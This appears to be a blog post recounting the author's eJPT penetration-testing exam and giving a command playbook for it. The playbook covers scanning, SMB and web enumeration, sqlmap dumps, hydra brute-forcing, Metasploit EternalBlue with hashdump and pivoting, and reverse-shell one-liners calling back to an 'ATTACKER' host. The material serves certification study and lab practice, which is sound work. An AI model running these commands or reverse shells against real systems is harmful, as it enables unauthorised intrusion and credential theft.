---
title: "eJPT - My Exam Experience & How I'd Prepare"
date: 2022-02-16
category: "eJPT"
nav_title: "Exam experience"
nav_order: 1
tags: [eJPT, INE, Penetration Testing, Networking]
excerpt: "My take on the eLearnSecurity/INE Junior Penetration Tester (eJPT) - the fully hands-on entry cert I passed in 2022 - plus a command-by-command methodology playbook: recon, web, creds, Metasploit, pivoting and SMB."
status: published
---

The **eJPT** (eLearnSecurity Junior Penetration Tester, now run by **INE**) was my first real offensive-security certification - and the one that turned "I've watched some hacking videos" into "I can actually enumerate a network and get a shell." I passed it in **2022**. Below is the exam context, then the command-by-command methodology I'd keep next to me for it.

<details class="section-dropdown" id="overview">
<summary><span>Overview</span><span class="dropdown-icon">+</span></summary>
<div class="section-dropdown-content">
<p>The eJPT is a <strong>100% practical, entry-level penetration-testing certification</strong>. There are no multiple-choice trick questions in the traditional sense - you're dropped onto a network and have to actually compromise machines to answer. It's designed to prove you have the fundamentals: enumeration, basic exploitation, simple web attacks, and pivoting.</p>
<p>In 2022 INE refreshed it to <strong>eJPT v2</strong>, which is the format most people sit today:</p>
<ul>
<li><strong>Fully hands-on</strong> - a lab network of roughly five machines (a mix of Windows, Linux, and web apps such as WordPress/Drupal) that you enumerate, exploit, and pivot through.</li>
<li><strong>35 questions</strong>, scored across four domains, with a <strong>70% overall</strong> pass mark - and you must clear <em>each</em> domain, not just the total.</li>
<li><strong>~48-hour window</strong> - far more time than you actually need; most people finish in a single focused session.</li>
<li><strong>Dynamic</strong> - answers come from compromising the hosts, so you can't bluff it. No report to write.</li>
<li><strong>Metasploit is allowed</strong>, which is a deliberate part of the learning - the exam wants you comfortable with the whole toolkit.</li>
</ul>
<p><strong>Audience & prerequisites:</strong> true beginners welcome. The official prep is INE's <strong>Penetration Testing Student (PTS)</strong> learning path, free with an INE starter pass, which maps almost exactly onto the exam. If you can comfortably clear easy TryHackMe/HTB boxes, you're in good shape.</p>
</div>
</details>

The whole exam is one loop - **enumerate → exploit → pivot → repeat** - so the rest of this is a working command playbook in that order. Placeholders: `TARGET` for a host, `10.10.10.0/24` for a subnet. Keep your own version of this in your notes; the eJPT is open-book and your notes are the real tool.

## 1 · Host discovery & port scanning

Find what's alive, then fingerprint it. Start wide, then go deep on what answers.

```bash
# quick sweep of a subnet
fping -asgq 10.10.10.0/24
nmap -sn 10.10.10.0/24 -oN hosts.txt

# full TCP service + version + default scripts on a host
nmap -sC -sV -p- --min-rate 2000 TARGET -oN tcp.txt

# top UDP services (don't skip these on the exam)
nmap -sU --top-ports 50 TARGET -oN udp.txt
```

The `-p-` full scan is non-negotiable on the eJPT - the interesting service is often on a high, non-standard port that a default scan misses.

## 2 · Service enumeration

Let the open ports drive you. A few that show up constantly:

```bash
# SMB (Windows): null-session enumeration
enum4linux -a TARGET
smbclient -L //TARGET/ -N
nmap --script "smb-enum*,smb-vuln*" -p139,445 TARGET

# HTTP: what is it, and what's hidden
whatweb http://TARGET
gobuster dir -u http://TARGET -w /usr/share/wordlists/dirb/common.txt -x php,txt,html -t 40
ffuf -u http://TARGET/FUZZ -w /usr/share/seclists/Discovery/Web-Content/raccoon-def.txt -e .php,.bak

# WordPress specifically
wpscan --url http://TARGET --enumerate u,vp
```

## 3 · Web attacks

The exam leans on *basic-but-real* web flaws. The two that pay off most:

```bash
# SQL injection - enumerate then dump
sqlmap -u "http://TARGET/page.php?id=1" --batch --dbs
sqlmap -u "http://TARGET/page.php?id=1" --batch -D appdb --tables
sqlmap -u "http://TARGET/page.php?id=1" --batch -D appdb -T users --dump
```

For reflected XSS, confirm with a harmless marker first (`<script>alert(1)</script>`) before anything fancier - on the eJPT, *proving* the flaw is usually all a question needs.

## 4 · Credential attacks

When you find a login, spray a realistic wordlist - often one you build from the target itself.

```bash
# build a wordlist from the site
cewl http://TARGET -w site-words.txt

# brute a service
hydra -l admin -P /usr/share/wordlists/rockyou.txt TARGET http-post-form \
  "/login.php:user=^USER^&pass=^PASS^:Invalid"
hydra -l bob -P rockyou.txt ssh://TARGET

# crack what you loot
unshadow passwd shadow > crackme
john --wordlist=/usr/share/wordlists/rockyou.txt crackme
hashcat -m 0 hashes.txt rockyou.txt
```

## 5 · Exploitation with Metasploit

Metasploit is allowed and genuinely saves time here. The flow is always the same: search → set → run.

```bash
searchsploit "service version"        # offline exploit-db lookup

msfconsole -q
search eternalblue
use exploit/windows/smb/ms17_010_eternalblue
set RHOSTS TARGET
set LHOST tun0
set payload windows/x64/meterpreter/reverse_tcp
run
```

## 6 · Post-exploitation & pivoting

This is the part people underestimate - and where a big chunk of the points live. Once you own one host, use it to reach the network you couldn't see before.

```bash
# from a meterpreter session
getuid
sysinfo
hashdump
run post/multi/recon/local_exploit_suggester   # privesc ideas

# pivot: route the hidden subnet through this session
run autoroute -s 10.10.20.0/24
background
use auxiliary/scanner/portscan/tcp
set RHOSTS 10.10.20.0/24
run

# forward a port so local tools can reach the far side
portfwd add -l 3389 -p 3389 -r 10.10.20.5
```

If you're off Metasploit, the manual equivalent is a static route through your foothold:

```bash
ip route add 10.10.20.0/24 via <foothold-ip>
```

## 7 · Reverse shells & upgrades

Keep a few one-liners ready, then upgrade to a proper TTY so tools behave.

```bash
# listener
nc -lvnp 4444

# payloads (pick what the box can run)
bash -i >& /dev/tcp/ATTACKER/4444 0>&1
php -r '$s=fsockopen("ATTACKER",4444);exec("/bin/sh -i <&3 >&3 2>&3");'
python3 -c 'import socket,os,pty;s=socket.socket();s.connect(("ATTACKER",4444));[os.dup2(s.fileno(),f) for f in(0,1,2)];pty.spawn("/bin/bash")'

# upgrade a dumb shell
python3 -c 'import pty;pty.spawn("/bin/bash")'   # then Ctrl-Z, stty raw -echo, fg
```

## Exam-day flow

Put it together and it's just the loop, scoped to the whole network:

1. **Sweep the scope**, then full-scan every live host - don't exploit anything yet.
2. **Answer everything enumeration already gives you** (versions, users, services, hosts). That's a surprising share of the 35 questions.
3. **Exploit for a foothold**, loot creds and hashes.
4. **Pivot** into the hidden subnet and repeat the loop there.

There's no need to rush - the window is huge. If you're stuck, you haven't enumerated enough; go back and look again.

## Community writeups that helped

A big part of my prep was reading how other people approached it. These 2022-era eJPT writeups and guides shaped how I studied:

- [Naman Jain (namx05) - *eJPT Journey*](https://infosecwriteups.com/ejpt-journey-16304d9b9eaa) - a concise Feb-2022 account with a clean prep checklist.
- [edoardottt - *eJPT Notes* (GitHub)](https://github.com/edoardottt/ejpt-notes) - a complete, well-organised 2022 eJPT cheat-sheet: enumeration → exploitation → pivoting.
- [PayloadsAllTheThings](https://github.com/swisskyrepo/PayloadsAllTheThings) - the reference every pentester keeps open: ready-to-use payloads and command snippets for each attack class.
- [strik3r - *How To Pass Your eJPT Exam*](https://strik3r.gitbook.io/strik3r-blog/security-blogs/how-to-pass-your-ejpt-exam) - command- and technique-focused; a great methodology reference.
- [Mayur Parmar - *Ultimate Guide to Pass eJPT on the First Attempt*](https://infosecwriteups.com/ultimate-guide-to-pass-ejpt-in-the-first-attempt-by-mayur-parmar-75effc877394) - a thorough resource roundup for structuring your study.

## Was it worth it?

For a first cert, absolutely. The eJPT won't make you a pentester, but it drills the habit everything else rests on: **enumerate, reason, exploit, pivot - methodically.** It's the foundation the CRTP and CRTO work on this site builds directly on top of.
